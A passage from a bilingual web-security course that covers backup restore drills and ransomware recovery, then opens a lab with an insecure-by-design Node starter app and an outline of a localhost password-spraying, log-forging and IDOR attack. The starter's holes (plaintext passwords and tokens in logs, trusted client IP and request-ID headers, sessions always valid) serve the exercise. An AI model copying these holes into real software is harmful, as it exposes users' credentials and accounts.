<p><strong>Khôi phục chính bản mà script này tạo.</strong> Làm trên máy diễn tập có khoá riêng, không phải VPS. Máy đó cần <code>rclone</code> (với khoá đọc), <code>gpg</code>, công cụ PostgreSQL không cũ hơn bản đã dump, và một PostgreSQL trống để nạp vào (đặt <code>PGHOST</code>, <code>PGUSER</code> cho đúng). Đoạn này dùng remote ví dụ nên không chạy nguyên văn trong bài.</p>
<pre><code class="language-bash">#!/usr/bin/env bash
set -euo pipefail
umask 077
stamp=20261206T020000Z                      <span class="tok-comment"># chọn mốc của bản cần khôi phục</span>
work=$(mktemp -d)
trap 'rm -rf "$work"' EXIT                  <span class="tok-comment"># thoát kiểu gì cũng xoá bản trần</span>
cd "$work"

rclone copy "offsite:myapp-backups/shop-$stamp.dump.gpg" .
rclone copy "offsite:myapp-backups/globals-$stamp.sql.gpg" .
rclone copy "offsite:myapp-manifests/manifest-$stamp.sha256" .
sha256sum -c "manifest-$stamp.sha256"       <span class="tok-comment"># sai hash là dừng ngay</span>

gpg --decrypt --output shop.dump "shop-$stamp.dump.gpg"   <span class="tok-comment"># chỉ máy này có khoá RIÊNG</span>
createdb shop_restore
pg_restore --exit-on-error --no-owner -d shop_restore shop.dump
psql -d shop_restore -c 'SELECT count(*), max(created_at) FROM orders'</code></pre>
<p><code>trap … EXIT</code> xoá thư mục tạm, tức là xoá bản trần, kể cả khi một lệnh giữa chừng lỗi. Database <code>shop_restore</code> vẫn chứa dữ liệu thật: kiểm xong thì <code>dropdb shop_restore</code>.</p>
<p><strong>Nếu <code>pg_restore</code> báo <code>role "…" does not exist</code></strong> (do lệnh GRANT: máy này chưa có role đó), đừng gõ tay lệnh nạp role sau khi script đã dừng. Lúc đó <code>trap</code> đã xoá thư mục tạm cùng tệp <code>globals-…sql.gpg</code>, và biến <code>$stamp</code> cũng không còn trong shell của bạn. Database <code>shop_restore</code> dở dang thì vẫn còn, nên chạy lại ngay sẽ vấp ở <code>createdb</code>. Làm theo ba bước:</p>
<ol>
<li>Xoá database dở dang: <code>dropdb shop_restore</code>.</li>
<li>Thêm dòng nạp role vào script, <strong>ngay trước</strong> <code>createdb shop_restore</code>:
<pre><code class="language-bash">gpg --decrypt "globals-$stamp.sql.gpg" | psql -d postgres   # dòng thêm vào
createdb shop_restore</code></pre></li>
<li>Chạy lại <strong>cả script</strong>.</li>
</ol>
<p>Khi dựng máy mới thật cũng dùng đúng dòng đó, ở đúng vị trí đó. <code>psql</code> có thể báo role đã tồn tại (<code>postgres</code>, hoặc role đã nạp từ lần trước): chuyện đó bình thường; đọc kỹ các lỗi khác.</p>
<p><strong>Nếu RPO của bạn là vài phút thì sao?</strong> Dump mỗi đêm không đủ. Tài liệu PostgreSQL còn lưu ý: ngoài trường hợp đơn giản, <code>pg_dump</code> thường không phải lựa chọn đúng để sao lưu định kỳ database production. Bước tiếp theo là <strong>PITR — Point-in-Time Recovery (khôi phục về một thời điểm)</strong>: một bản sao nền (base backup) cộng với việc lưu liên tục <strong>WAL (nhật ký ghi trước của PostgreSQL)</strong>, rồi "phát lại" tới ngay trước câu lệnh gây hoạ. Học sâu ở <a href="/courses/postgresql">khoá PostgreSQL</a>.</p>

<h3>9. Sự cố thật: GitLab, 31/01/2017</h3>
<p>Theo biên bản công khai của chính GitLab: một kỹ sư định xoá dữ liệu trên máy database phụ nhưng chạy lệnh trên <strong>máy chính</strong>. Rồi họ phát hiện các đường lui đều hổng:</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">pg_dump hằng ngày lên S3</div><div class="lz-nsub">Bucket trống: chạy sai phiên bản pg_dump (9.2 cho PostgreSQL 9.6) nên lỗi.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Email báo lỗi</div><div class="lz-nsub">Bị từ chối vì thiếu DMARC (cơ chế xác thực email) nên không ai biết sao lưu đang hỏng.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Ảnh chụp đĩa Azure và máy phụ</div><div class="lz-nsub">Ảnh chụp không bật cho máy database; dữ liệu máy phụ đã bị xoá trong lúc đồng bộ lại.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Cái cứu được</div><div class="lz-nsub">Một ảnh chụp LVM (lớp quản lý đĩa của Linux) tạo tay khoảng 6 giờ trước đó. Việc chép dữ liệu mất khoảng 18 giờ.</div></div></div>
</div>
<p>Đây không phải tấn công, nhưng là bài học trọn vẹn cho ransomware: dữ liệu trong khoảng sau ảnh chụp bị mất, và "có nhiều cơ chế sao lưu" không bằng "có một cơ chế đã thử".</p>

<h3>10. Khi đã bị mã hoá, và cách phát hiện sớm</h3>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Cách ly</span><span class="lz-t">Ngắt mạng máy nhiễm, khoá đường tới kho sao lưu</span><span class="lz-d">Giữ bằng chứng như Bài 9.3; đừng vội xoá máy.</span></div>
<div class="lz-step"><span class="lz-k">Chọn mốc</span><span class="lz-t">Tìm lúc kẻ xấu lọt vào</span><span class="lz-d">Chọn bản sao trước mốc đó, không phải cứ bản mới nhất.</span></div>
<div class="lz-step"><span class="lz-k">Dựng sạch</span><span class="lz-t">Máy mới, bản dựng từ mã nguồn tin được</span><span class="lz-d">Không khôi phục đè lên máy nhiễm: cửa sau có thể còn đó.</span></div>
<div class="lz-step"><span class="lz-k">Đổi khoá, vá</span><span class="lz-t">Xoay mọi bí mật, bịt đường vào</span><span class="lz-d">Rồi mới mở lại web, và thông báo đúng sự thật.</span></div>
</div>
<p><strong>Phát hiện và kiểm thử:</strong></p>
<ul>
<li><strong>Dead man's switch (báo động khi im lặng)</strong>: job sao lưu thành công thì gửi tín hiệu; quá giờ không thấy tín hiệu thì báo.</li>
<li>Cảnh báo khi kích thước bản mới lệch mạnh so với các bản trước, hoặc khi có lệnh xoá hàng loạt trong kho (xem <a href="/courses/web-security/learn?lessonSlug=sec-9-2-phat-hien">Bài 9.2</a>).</li>
<li>Kiểm quyền thủ công trên kho thử của bạn: dùng đúng khoá của web server, thử xoá và ghi đè như Demo 4. Phải bị từ chối, hoặc phiên bản cũ vẫn còn.</li>
<li>Công cụ người ta dùng: <code>pgBackRest</code> hay <code>Barman</code> (PostgreSQL), <code>restic</code> hay <code>BorgBackup</code> (tệp), cộng dịch vụ sao lưu của nhà cung cấp mây.</li>
</ul>

<h3>11. Cách làm đúng và cách làm CHƯA ĐỦ</h3>
<table><thead><tr><th>Chưa đủ (tưởng đủ)</th><th>Vì sao hổng</th><th>Làm đúng</th></tr></thead><tbody>
<tr><td>Có replica rồi</td><td>Lệnh xoá cũng được sao sang</td><td>Replica <em>và</em> bản sao có phiên bản</td></tr>
<tr><td>Dump vào <code>/var/backups</code> cùng VPS</td><td>Mất máy là mất cả hai</td><td>Thêm bản ở nơi khác, tài khoản khác</td></tr>
<tr><td>Đẩy lên mây bằng khoá toàn quyền</td><td>Kẻ chiếm VPS xoá được</td><td>Khoá tối thiểu + khoá chống xoá, hoặc kéo</td></tr>
<tr><td>Luôn ghi vào <code>latest.dump</code></td><td>Bản hỏng đè bản tốt</td><td>Tên theo thời gian, có retention</td></tr>
<tr><td>Thấy tệp trong danh sách là yên tâm</td><td>Rỗng, cụt, cũ vẫn có tên</td><td>Khôi phục thử và hỏi dữ liệu</td></tr>
<tr><td>Mã hoá, khoá để cạnh bản sao</td><td>Lộ cùng nhau, mất cùng nhau</td><td>Khoá cất tách, có bản dự phòng</td></tr>
</tbody></table>
<p><strong>Biến thể nâng cao hay bị hỏi:</strong> sao lưu <em>full</em> (toàn bộ), <em>incremental</em> (phần đổi từ lần sao gần nhất), <em>differential</em> (phần đổi từ lần full gần nhất). Incremental tốn ít chỗ nhưng khôi phục phải ghép cả chuỗi: hỏng một mắt là đứt. Ngoài ra còn PITR, kho bất biến, và crypto-shredding (huỷ khoá để bản sao đã mã hoá không đọc được nữa — dùng khi phải xoá dữ liệu cá nhân, xem <a href="/courses/privacy-data-law">khoá bảo vệ dữ liệu</a>).</p>

<h3>12. Bên Spring Boot thì sao?</h3>
<p>Sao lưu database thường làm ở tầng hạ tầng (cron, công cụ), không nhét vào app web — vì app bị chiếm thì khoá sao lưu cũng lộ. Phần Spring làm tốt là <strong>kiểm bản đã khôi phục</strong>. Đoạn dưới không chạy trong bài; cùng ý với Demo 3. <code>@SpringBootTest</code> là annotation (nhãn đánh dấu trong Java) bảo JUnit khởi động ứng dụng Spring để test; <code>@Test</code> đánh dấu một ca test; <code>Long.class</code> báo kiểu kết quả cần nhận.</p>
<pre><code class="language-java">// Chạy với spring.datasource.url trỏ vào database VỪA KHÔI PHỤC (không phải prod)
@SpringBootTest
class RestoreDrillTest {
  @Autowired JdbcTemplate jdbc;

  @Test
  void restoredDataIsFreshAndComplete() {
    Long rows = jdbc.queryForObject("SELECT count(*) FROM orders", Long.class);
    Boolean fresh = jdbc.queryForObject(
        "SELECT max(created_at) &gt; now() - interval '24 hours' FROM orders", Boolean.class);
    assertTrue(rows != null &amp;&amp; rows &gt; 0);
    assertEquals(Boolean.TRUE, fresh);
  }
}</code></pre>
<p>Nhớ tắt các job <code>@Scheduled</code> (hẹn giờ) và cấu hình gửi email/thanh toán thật trong profile diễn tập, kẻo bản khôi phục thử gửi thư cho người dùng thật.</p>

<h3>Ở công ty làm thế nào</h3>
<p>Thường có tài liệu ghi RPO/RTO cho từng hệ thống, người chịu trách nhiệm, và lịch diễn tập. Khi đi OJT, bạn hỏi được những câu này:</p>
<ul>
<li>☐ Cái gì được sao, bao lâu một lần, giữ bao lâu?</li>
<li>☐ Bản sao nằm ở đâu, ai xoá được? Có bản bất biến hoặc ngoại tuyến không?</li>
<li>☐ Khoá giải mã cất ở đâu, nếu người giữ nghỉ việc thì sao?</li>
<li>☐ Lần khôi phục thử gần nhất là khi nào, mất bao lâu?</li>
<li>☐ Job sao lưu hỏng thì ai nhận báo động?</li>
<li>☐ Trước migration nguy hiểm đã có bản chụp và cách quay lui chưa?</li>
</ul>
<p>Là thực tập sinh: đừng bao giờ chạy lệnh khôi phục lên môi trường thật khi chưa có người duyệt, và kiểm tên máy trong dấu nhắc lệnh trước mọi lệnh xoá.</p>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<p><strong>1. "Đã có replica, cần sao lưu nữa không?"</strong> Có. Replica chống chết máy; nó sao cả lệnh xoá. Sao lưu cho phép quay về quá khứ.</p>
<p><strong>2. "Làm sao biết bản sao lưu dùng được?"</strong> Khôi phục định kỳ vào môi trường tách biệt, tự động kiểm số liệu và độ mới, đo thời gian so với RTO, báo động khi job im lặng.</p>
<p><strong>3. "Chống ransomware cho bản sao thế nào?"</strong> Nhiều bản theo 3-2-1, ít nhất một bản ngoại tuyến hoặc bất biến, khoá trên server ít quyền nhất có thể (không sửa được cấu hình bucket), bucket lock hoặc Object Lock chặn xoá và ghi đè, retention đủ dài, và diễn tập.</p>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Chạy Demo 1 và Demo 3 trong <code>chay/sec-9-4-sao-luu/</code>. Viết một câu giải thích vì sao <code>stale.db</code> bị loại dù cùng kích thước với <code>good.db</code>.</li>
<li>Trên bản sao của <code>03-restore-drill.mjs</code>, đổi <code>RPO_HOURS</code> thành <code>24</code> và đoán kết quả trước khi chạy.</li>
<li>Vẫn trên bản sao đó, tạo tệp thứ năm: bản mới nhưng đã <code>DELETE FROM users WHERE id = 2</code>, thêm vào mảng <code>results</code>. Bài kiểm phải bắt được đơn mồ côi.</li>
<li>Trên bản sao của <code>04-delete-guard.mjs</code>, thêm thử nghiệm <code>GET db-mon.enc</code> bằng khoá bị cắp; ở bản vá phải nhận <code>403</code>.</li>
<li>Viết cho dự án của bạn một trang: RPO, RTO, bản sao ở đâu, ai xoá được, ngày diễn tập đầu tiên.</li>
</ol><p><strong>Đạt khi:</strong> ở bước 2 <code>stale.db</code> chuyển sang <code>PASS</code>; ở bước 3 dòng lỗi có chữ <code>orders without a user</code>; ở bước 4 thấy <code>403 read denied</code> ở phần vá.</p></div>

<p><strong>Lời giải (tự làm xong mới đọc).</strong></p>
<p><strong>Bước 1:</strong> Demo 3 in <code>passed 1/4</code>. <code>stale.db</code> bị loại vì bài kiểm đọc <em>nội dung</em>: đơn mới nhất đã cũ 20 giờ, vượt RPO 6 giờ. Kích thước bằng nhau vì SQLite cấp tệp theo từng trang cố định, ít dòng hơn vẫn có thể chiếm cùng số trang.</p>
<p><strong>Bước 2:</strong> 20 giờ không còn lớn hơn 24 giờ, nên <code>stale.db</code> thành <code>PASS</code> và tổng là <code>passed 2/4</code>. Tệp vẫn thiếu 19 đơn: RPO nới ra thì bạn đang chấp nhận mất chúng.</p>
<p><strong>Bước 3</strong> (giữ <code>RPO_HOURS = 24</code>): thay dòng <code>const results</code> bằng đoạn dưới. Phải chép <code>good.db</code> ra tệp mới, mở ở chế độ ghi (không có <code>readOnly</code>), xoá, đóng, và làm tất cả <em>trước</em> khi chạy <code>drill</code>.</p>
<pre><code class="language-javascript">fs.copyFileSync(file('good.db'), file('orphan.db'));
const o = new DatabaseSync(file('orphan.db'));      <span class="tok-comment">// mở ở chế độ ghi</span>
o.exec('DELETE FROM users WHERE id = 2');
o.close();

const results = ['good.db', 'empty.db', 'error.db', 'stale.db', 'orphan.db'].map(drill);</code></pre>
<p>Các dòng đáng chú ý trong output:</p>
<div class="out">PASS stale.db  size=12288 rows=11 under1s=true
FAIL orphan.db size=12288 rows=30 under1s=true
     - 15 orders without a user
passed 2/5</div>
<p>Có 15 đơn mồ côi vì 30 đơn chia đều cho hai người dùng.</p>
<p><strong>Bước 4:</strong> thêm một dòng vào mảng <code>attempts</code>:</p>
<pre><code class="language-javascript">    ['DELETE', 'db-tue.enc'],
    ['GET', 'db-mon.enc'],                          <span class="tok-comment">// thử đọc bằng khoá bị cắp</span></code></pre>
<p>Dòng đầu thuộc phần có lỗ, dòng sau thuộc phần vá:</p>
<div class="out">  GET    db-mon.enc -&gt; 200 read ok
  GET    db-mon.enc -&gt; 403 read denied</div>
<p><strong>Bước 5</strong> không có một đáp án đúng. Ví dụ: "RPO 24 giờ, RTO 4 giờ; bản gần ở VPS, bản xa ở bucket R2 có bucket lock 30 ngày; chỉ tài khoản quản trị gỡ được luật; diễn tập đầu tiên: Chủ nhật tuần này".</p>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Backup / Restore (sao lưu / khôi phục)</span><span class="v">Tạo bản dữ liệu riêng / dựng dữ liệu lại từ bản đó.</span></div>
<div class="kv"><span class="k">Ransomware (mã độc tống tiền)</span><span class="v">Phần mềm mã hoá dữ liệu để đòi tiền chuộc.</span></div>
<div class="kv"><span class="k">RPO / RTO (mất tối đa / chết tối đa)</span><span class="v">Giới hạn dữ liệu được mất và thời gian được ngừng.</span></div>
<div class="kv"><span class="k">Offline backup (bản sao ngoại tuyến)</span><span class="v">Bản không kết nối với hệ thống đang chạy.</span></div>
<div class="kv"><span class="k">Immutable storage (kho bất biến)</span><span class="v">Kho từ chối ghi đè hoặc xoá trong thời hạn khoá.</span></div>
<div class="kv"><span class="k">Restore drill (diễn tập khôi phục)</span><span class="v">Khôi phục thử vào nơi tách biệt và kiểm dữ liệu.</span></div>
<div class="kv"><span class="k">PITR (khôi phục về một thời điểm)</span><span class="v">Bản nền cộng nhật ký WAL, phát lại tới mốc chọn.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Chọn RPO và RTO trước, rồi mới chọn công cụ và lịch.</li>
<li>Đồng bộ, replica, RAID, volume không thay được bản sao có phiên bản.</li>
<li>Giữ 3-2-1 và ít nhất một bản ngoại tuyến hoặc bất biến.</li>
<li>Máy chủ web bị chiếm cũng không được xoá, ghi đè hay đọc được bản sao cũ.</li>
<li>Mã hoá bản sao, cất khoá tách riêng, kiểm hash.</li>
<li>Chỉ khôi phục thử thành công mới chứng minh bản sao dùng được.</li>
</ul>
<a class="link-card" href="https://www.ncsc.gov.uk/blog-post/offline-backups-in-an-online-world" target="_blank" rel="noopener">
  <span class="lc-ico">🇬🇧</span>
  <span class="lc-body"><span class="lc-title">NCSC — Bản sao ngoại tuyến trong thế giới trực tuyến</span><span class="lc-sub">Giải thích 3-2-1, bản ngoại tuyến, quyền truy cập kho và việc kiểm bản sao định kỳ.</span></span>
</a>
<a class="link-card" href="https://www.postgresql.org/docs/current/backup.html" target="_blank" rel="noopener">
  <span class="lc-ico">🐘</span>
  <span class="lc-body"><span class="lc-title">PostgreSQL — Sao lưu và khôi phục</span><span class="lc-sub">Ba cách sao lưu chính thức: dump SQL, chép tệp, lưu WAL liên tục (PITR).</span></span>
</a>
<a class="link-card" href="https://www.postgresql.org/docs/current/app-pgrestore.html" target="_blank" rel="noopener">
  <span class="lc-ico">♻️</span>
  <span class="lc-body"><span class="lc-title">PostgreSQL — pg_restore</span><span class="lc-sub">Tra các tuỳ chọn như --exit-on-error, --single-transaction, --list.</span></span>
</a>
<a class="link-card" href="https://about.gitlab.com/blog/2017/02/10/postmortem-of-database-outage-of-january-31/" target="_blank" rel="noopener">
  <span class="lc-ico">📓</span>
  <span class="lc-body"><span class="lc-title">GitLab — Biên bản sự cố database 31/01/2017</span><span class="lc-sub">Đọc để thấy nhiều cơ chế sao lưu cùng hỏng ra sao.</span></span>
</a>
<a class="link-card" href="https://docs.aws.amazon.com/AmazonS3/latest/userguide/object-lock.html" target="_blank" rel="noopener">
  <span class="lc-ico">🔒</span>
  <span class="lc-body"><span class="lc-title">Amazon S3 — Object Lock</span><span class="lc-sub">Phân biệt governance mode và compliance mode.</span></span>
</a>
<a class="link-card" href="https://developers.cloudflare.com/r2/buckets/bucket-locks/" target="_blank" rel="noopener">
  <span class="lc-ico">🪣</span>
  <span class="lc-body"><span class="lc-title">Cloudflare R2 — Bucket locks</span><span class="lc-sub">Đặt thời hạn chặn xoá, ghi đè; xem ai gỡ được luật.</span></span>
</a>
<a class="link-card" href="https://attack.mitre.org/techniques/T1490/" target="_blank" rel="noopener">
  <span class="lc-ico">🎯</span>
  <span class="lc-body"><span class="lc-title">MITRE ATT&amp;CK T1490 — Inhibit System Recovery</span><span class="lc-sub">Cách kẻ tấn công phá đường khôi phục.</span></span>
</a>
<a class="link-card" href="https://www.nomoreransom.org/" target="_blank" rel="noopener">
  <span class="lc-ico">🗝️</span>
  <span class="lc-body"><span class="lc-title">No More Ransom</span><span class="lc-sub">Công cụ giải mã miễn phí cho một số họ mã độc tống tiền.</span></span>
</a>
</div>
`,
    },
    {
      title: "9.5 — 🧪 Lab 9: One night under attack & Project Milestone 9|||9.5 — 🧪 Lab chương 9: Một đêm bị tấn công + 🛠 Mốc dự án 9",
      slug: "sec-9-5-lab",
      type: "EXERCISE",
      isFreePreview: true,
      description: "Sửa một app thử để log không lộ bí mật, phát hiện được tấn công, thu hồi phiên, giữ bằng chứng và khôi phục thử được bản sao lưu, rồi áp vào dự án của bạn.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 9 · Lesson 9.5 · Lab &amp; Project Milestone 9</span>
<h2>On the night of an attack you can only use what you prepared beforehand</h2>
<p class="lead">This lab combines the four lessons of Chapter 9: clean logging (9.1), attack detection (9.2), incident response (9.3) and backups (9.4). You get a practice app that is deliberately wrong in all four areas, you fix a single file, and a grader scores it. Then you apply the same steps to your own project (Project Milestone 9).</p>

<h3>1. Context and task</h3>
<p>Think of a <strong>fire drill</strong>. The alarm, the extinguisher, the exit and the documents stored elsewhere must exist <em>before</em> the fire. In software these are logs, alerts, a way to revoke sessions, and backups.</p>
<p>A realistic situation: you are an intern looking after a lab room booking API. On Monday someone reports "my account shows strange activity". You open the log and find plain text passwords in it, suspicious IPs everywhere, no alert, a "locked" account whose thief can still call the API, and a single backup file called <code>latest.db</code>. Your task: make sure the next night does not go the same way.</p>
<div class="callout danger"><strong>Ethics rule:</strong> every attack in this lab runs only against the practice app that the script itself starts on <code>127.0.0.1</code>. Never run password spraying or path probing against a school, company or other person's server without written permission. All accounts and IP addresses here are fake.</div>
<p>The attack the script replays:</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Password spraying</span><span class="lz-d">Try <strong>one</strong> common password on many accounts, with forged IP headers.</span></div>
<div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Forge a log line</span><span class="lz-d">Put a line break in the email field so the log appears to show an admin login.</span></div>
<div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">One account falls</span><span class="lz-d">Account binh has a weak password: login returns 200.</span></div>
<div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Probe other people's bookings</span><span class="lz-d">IDOR (changing an id to read another user's data): three 403 answers.</span></div>
</div>
<p>Why practise this: the real cases you met in this chapter each broke at one link of the detect – respond – recover chain.</p>
<ul>
<li><strong>Facebook, 2019:</strong> disclosed that user passwords had been stored in readable form in internal logs. Defence: log only allowed fields (Lesson 9.1).</li>
<li><strong>Target, 2013:</strong> security tooling raised alerts that were not acted on in time. Defence: fewer alerts with clear severity (Lesson 9.2).</li>
<li><strong>Cloudflare, November 2023:</strong> the attacker used a token and service accounts that had not been rotated after the Okta incident. Defence: revoke everything, then test the old credential (Lesson 9.3).</li>
<li><strong>GitLab, January 2017:</strong> a database was deleted by mistake and several backup paths turned out broken. Defence: restore drills (Lesson 9.4).</li>
</ul>
<div class="note-ct">From a real student project (15 November 2026): a password change incremented <code>roleVersion</code> (the login session version number) in the database, but the REST token checks never compared it, so an old token kept working and could even be refreshed. The fix checks the version on every path, returns <code>401 SESSION_REVOKED</code> and adds tests. Check C6 of this lab recreates that kind of bug.</div>
<p>Lab map: each area matches a lesson and some graded checks (C1…C9). The chapter belongs to <strong>A09:2025 Security Logging and Alerting Failures</strong> in the OWASP Top 10; containment and backups are the response skills that go with it.</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">9.1 · Logging</span><span class="lz-v">C1 no secrets · C2 one event per JSON line · C3 the client cannot choose the request ID or IP</span></div>
<div class="lz-layer"><span class="lz-k">9.2 · Detection</span><span class="lz-v">C4 catch three attacks · C5 no false positives</span></div>
<div class="lz-layer"><span class="lz-k">9.3 · Response</span><span class="lz-v">C6 containment kills every session of exactly one user and blocks new logins while locked · C7 tampered evidence is noticed</span></div>
<div class="lz-layer"><span class="lz-k">9.4 · Backups</span><span class="lz-v">C8 versioned and encrypted · C9 the restore drill rejects bad copies</span></div>
</div>

<h3>2. Setup</h3>
<p>You need Node 22.13 or newer (22.5–22.12 need the <code>--experimental-sqlite</code> flag). No packages. An <code>ExperimentalWarning</code> about SQLite is normal. Create the folder <code>chay/sec-9-5-lab/</code> with five files:</p>
<table>
<thead><tr><th>File</th><th>Where it comes from</th><th>Do you edit it?</th></tr></thead>
<tbody>
<tr><td><code>server.mjs</code></td><td>Copy from section 3</td><td>No</td></tr>
<tr><td><code>app-starter.mjs</code></td><td>Copy from section 3</td><td>No (keep as the original)</td></tr>
<tr><td><code>01-incident-night.mjs</code></td><td>Copy from section 3</td><td>No</td></tr>
<tr><td><code>02-grade.mjs</code></td><td>Copy from section 5</td><td>No</td></tr>
<tr><td><code>my-app.mjs</code></td><td>An exact copy of <code>app-starter.mjs</code> (the <code>cp</code> command below)</td><td><strong>Yes — the only file you edit</strong></td></tr>
</tbody>
</table>
<p>Section 7 uses one optional extra file, <code>03-half-fix.mjs</code>; that section says how to run it. Ports used: 18550, 18552.</p>
<pre><code class="language-bash">cd chay/sec-9-5-lab
cp app-starter.mjs my-app.mjs
node 01-incident-night.mjs my-app.mjs
node 02-grade.mjs my-app.mjs</code></pre>
<p><code>cp</code> also works in Windows PowerShell. Some JavaScript syntax used in the code, each with a short example:</p>
<ul>
<li><code>await import(url)</code>: load a code file at run time, so the grader accepts your file name from the command line (<code>process.argv[2]</code>).</li>
<li><code>for await (const chunk of req) raw += chunk;</code>: read the request body piece by piece.</li>
<li><code>{ ...(token &amp;&amp; { authorization: 'x' }) }</code>: add the field only when <code>token</code> has a value.</li>
<li><code>user?.name</code> and <code>db?.close()</code>: skip quietly when the left side is empty.</li>
<li><code>[&#92;p{Cc}]</code> in a regex with the <code>u</code> flag: any control character (line breaks, terminal colour codes…).</li>
<li><code>writeFileSync(file, data, { flag: 'wx' })</code>: create only; fail if the file exists.</li>
</ul>

<h3>3. Starter code (it runs, but it is wrong)</h3>
<p><code>server.mjs</code> is the frame: a small API with <code>/login</code> and <code>/api/bookings/:id</code>. It calls your functions to create the request ID, read the IP, write the log and check the session. <code>/login</code> refuses (401, still logged) when <code>user.locked</code> is <code>true</code>, even with the correct password. The <code>call</code> helper plays the <strong>reverse proxy</strong> (a server in front of the app, such as nginx): it connects from <code>127.0.0.1</code> and sets <code>X-Real-IP</code> to the client's "real" IP. The frame is simplified for the lab (data in memory, no TLS, no rate limit, bad JSON is not handled) — do not copy it to production.</p>
<pre><code class="language-javascript">import http from 'node:http';
import { createHmac, randomBytes, scryptSync, timingSafeEqual } from 'node:crypto';

const KEY = randomBytes(32);
const sign = (data) =&gt; createHmac('sha256', KEY).update(data).digest('base64url');
const hash = (password, salt) =&gt; scryptSync(password, salt, 32);
const same = (a, b) =&gt; a.length === b.length &amp;&amp; timingSafeEqual(a, b);

export function makeDb() {
  const user = (id, email, password) =&gt; {
    const salt = randomBytes(16);
    return { id, email, salt, hash: hash(password, salt), sv: 1, locked: false };
  };
  return {
    users: [user('u1', 'an@lab.test', 'An-Dung-Mat-Khau-9'), user('u2', 'binh@lab.test', 'Xuan2026!')],
    bookings: { b1: 'u1', b2: 'u2', b3: 'u1', b4: 'u1', b5: 'u1' },
  };
}

function readToken(req) {
  const [body, mac] = (req.headers.authorization ?? '').replace('Bearer ', '').split('.');
  if (!mac || !same(Buffer.from(mac), Buffer.from(sign(body)))) return null;
  return JSON.parse(Buffer.from(body, 'base64url'));
}

export async function startApp(impl, db, lines, port) {
  const server = http.createServer(async (req, res) =&gt; {
    let raw = '';
    for await (const chunk of req) raw += chunk;
    const body = raw ? JSON.parse(raw) : {};
    const url = new URL(req.url, 'http://lab');
    const entry = {
      ts: new Date().toISOString(), requestId: impl.requestId(req), ip: impl.clientIp(req),
      method: req.method, url: req.url, headers: req.headers, body,
    };
    const reply = (status, data, event, extra = {}) =&gt; {
      lines.push(impl.toLogLine({ ...entry, ...extra, event, status }));
      res.writeHead(status, { 'content-type': 'application/json', 'x-request-id': entry.requestId });
      res.end(JSON.stringify(data));
    };
    if (url.pathname === '/login') {
      const email = String(body.email ?? '');
      const user = db.users.find((u) =&gt; u.email === email);
      if (!user || !same(user.hash, hash(String(body.password ?? ''), user.salt)) || user.locked)
        return reply(401, { error: 'bad credentials' }, 'login', { email });
      const data = Buffer.from(JSON.stringify({ uid: user.id, sv: user.sv })).toString('base64url');
      return reply(200, { token: data + '.' + sign(data) }, 'login', { email, actorId: user.id });
    }
    const token = readToken(req);
    const user = token &amp;&amp; db.users.find((u) =&gt; u.id === token.uid);
    if (!user || !impl.sessionValid(user, token)) return reply(401, { error: 'no session' }, 'auth');
    const id = url.pathname.split('/').pop();
    if (db.bookings[id] !== user.id) return reply(403, { error: 'forbidden' }, 'authz', { actorId: user.id });
    return reply(200, { id, owner: user.id }, 'read', { actorId: user.id });
  });
  await new Promise((ok) =&gt; server.listen(port, '127.0.0.1', ok));
  const call = async (path, { ip = '203.0.113.7', token, body, headers = {} } = {}) =&gt; {
    const res = await fetch('http://127.0.0.1:' + port + path, {
      method: body ? 'POST' : 'GET',
      headers: { 'x-real-ip': ip, ...(token &amp;&amp; { authorization: 'Bearer ' + token }), ...headers },
      body: body &amp;&amp; JSON.stringify(body),
    });
    return { status: res.status, ...(await res.json()) };
  };
  return { call, close: () =&gt; server.close() };
}</code></pre>
<p>The file you will fix:</p>
<pre><code class="language-javascript">import { copyFileSync, statSync } from 'node:fs';
import { join } from 'node:path';

export const requestId = (req) =&gt; req.headers['x-request-id'] || String(Date.now());

export const clientIp = (req) =&gt;
  (req.headers['x-forwarded-for'] || req.socket.remoteAddress).split(',')[0];

export const toLogLine = (e) =&gt;
  &#96;[&#36;{e.status}] &#36;{e.event} ip=&#36;{e.ip} user=&#36;{e.email ?? e.actorId} url=&#36;{e.url} &#96; +
  &#96;auth=&#36;{e.headers.authorization ?? '-'} body=&#36;{e.body.password ?? '-'}&#96;;

export const sessionValid = (user, token) =&gt; true;

export const contain = (user) =&gt; {
  user.passwordResetRequired = true;
};

export const detect = (events) =&gt; [];

export const sealEvidence = (lines) =&gt; ({ data: lines.join('&#92;n'), sha256: '' });

export const verifyEvidence = (data, sha256) =&gt; true;

export function backupDb(db, dir, key, now) {
  const file = join(dir, 'latest.db');
  copyFileSync(db.prepare('PRAGMA database_list').get().file, file);
  return { file, sha256: '' };
}

export function restoreDrill(file, sha256, key, dir, now) {
  return { ok: statSync(file).size &gt; 0, reasons: [] };
}</code></pre>
<p>The script that replays the attack night. When <em>printing to the screen</em>, it drops <code>ts</code> and shortens <code>requestId</code> and tokens for readability. It then contains binh on the same app that was just attacked, prints the UTC time, re-tests, passes the <em>untouched</em> log through your <code>sealEvidence</code> and writes it to <code>evidence-&lt;time&gt;.log</code> in the current folder (a new file per run, never overwritten). Do not commit these files; the one produced by the starter even holds the fake passwords in readable form.</p>
<pre><code class="language-javascript">import { writeFileSync } from 'node:fs';
import { pathToFileURL } from 'node:url';
import { resolve } from 'node:path';
import { makeDb, startApp } from './server.mjs';

const impl = await import(pathToFileURL(resolve(process.argv[2])));
const lines = [];
const db = makeDb();
const app = await startApp(impl, db, lines, 18550);
try {
